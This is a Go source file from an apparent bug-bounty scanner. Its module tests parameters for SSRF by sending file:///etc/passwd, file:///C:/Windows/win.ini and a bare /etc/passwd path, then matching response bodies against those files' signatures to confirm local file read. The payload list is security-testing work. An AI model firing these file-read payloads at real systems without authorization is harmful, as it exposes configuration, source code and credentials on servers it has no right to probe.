package ssrf

import (
	"context"
	"fmt"
	"net/url"
	"regexp"
	"strings"

	"bbtool/internal/httpcheck"
)

// filePayloads are file:// URLs -- if a server-side HTTP-fetching
// client also honors the file:// scheme (common: many HTTP client
// libraries default to allowing it unless explicitly restricted), an
// SSRF parameter becomes a full arbitrary local file read. matches
// confirms the response contains that file's real, unmistakable
// content, via httpcheck.LooksLikeLinuxPasswdFile -- the same shared
// signature `lfirce`/`xxe`/`uploadtest` use for path-traversal LFI/XXE/
// upload-triggered file reads.

// windowsIniFontsRe and windowsIniHeaderRe are checked TOGETHER (see
// looksLikeWinIni below), not as alternatives -- a real win.ini always
// has both the "[fonts]" section header and the "for 16-bit app
// support" comment line, but either ONE alone is weak: a markdown-style
// reference link or a documentation heading literally reading
// "[Fonts]" could false-match on that one alone.
var windowsIniFontsRe = regexp.MustCompile(`(?i)\[fonts\]`)
var windowsIniHeaderRe = regexp.MustCompile(`(?i)for 16-bit app support`)

func looksLikeWinIni(body string) bool {
	return windowsIniFontsRe.MatchString(body) && windowsIniHeaderRe.MatchString(body)
}

type filePayload struct {
	name    string
	url     string
	matches func(body string) bool
}

var filePayloads = []filePayload{
	{"Linux /etc/passwd via file://", "file:///etc/passwd", httpcheck.LooksLikeLinuxPasswdFile},
	{"Windows win.ini via file://", `file:///C:/Windows/win.ini`, looksLikeWinIni},
	// A bare, scheme-less path is tried too -- some SSRF-vulnerable
	// fetchers built on a generic "open this path" call (rather than a
	// real HTTP client) accept a local path directly, no file:// prefix
	// needed at all.
	{"Linux /etc/passwd via bare path", "/etc/passwd", httpcheck.LooksLikeLinuxPasswdFile},
}

// testFileReadParam tries every filePayload through get, stopping at
// the first response whose body contains that file's real content.
func testFileReadParam(ctx context.Context, paramName string, get func(string) (fetchResult, string, error)) *Finding {
	for _, fp := range filePayloads {
		if ctx.Err() != nil {
			return nil
		}
		res, testURL, err := get(fp.url)
		if err != nil || res.status < 200 || res.status >= 300 {
			continue
		}
		// Same defensive 4-way strip as metadata.go's testMetadataParam
		// (raw, URL-encoded, alphanumeric-only, JSON-string-escaped) --
		// a page that merely reflects the raw payload URL verbatim
		// (never actually fetching it server-side) shouldn't be able to
		// false-positive just because the URL string happens to overlap
		// with the real-content signature. This file's own single-form
		// strip was never actually exploitable as a false positive given
		// filePayloads' own httpcheck.LooksLikeLinuxPasswdFile/
		// looksLikeWinIni signatures and these specific payload URLs
		// (confirmed live, 2026-10-23, a project self-audit fork
		// review) -- widened anyway for defense-in-depth/consistency, so
		// any future filePayloads entry doesn't silently reintroduce the
		// exact bug class metadata.go itself had to fix twice.
		stripped := strings.ReplaceAll(res.body, fp.url, "")
		stripped = strings.ReplaceAll(stripped, url.QueryEscape(fp.url), "")
		stripped = strings.ReplaceAll(stripped, alphanumericOnly(fp.url), "")
		stripped = strings.ReplaceAll(stripped, strings.ReplaceAll(fp.url, "/", `\/`), "")
		if !fp.matches(stripped) {
			continue
		}
		return &Finding{
			Title:    "SSRF confirmed: local file read via parameter " + paramName,
			Severity: SeverityCritical, Exploited: true,
			Description: fmt.Sprintf("Setting parameter %q to %s (%s) returned that file's real, unmistakable content -- "+
				"the server-side fetcher behind this SSRF-prone parameter also honors local file access, turning this into "+
				"a full arbitrary local file read (configuration files, source code, credentials -- anything the server "+
				"process itself can read).",
				paramName, fp.url, fp.name),
			// Full body, not a short prefix: fetchResult's own read
			// already caps this at 256KB (see ssrf.go's fetch), and a
			// human verifying this finding needs to see everything that
			// came back, not just its first few hundred characters --
			// see metadata.go's identical fix for why a short prefix
			// specifically hides exactly the evidence needed to spot a
			// false positive.
			Evidence: res.body,
			URL:      testURL, RawRequest: res.rawReq,
		}
	}
	return nil
}
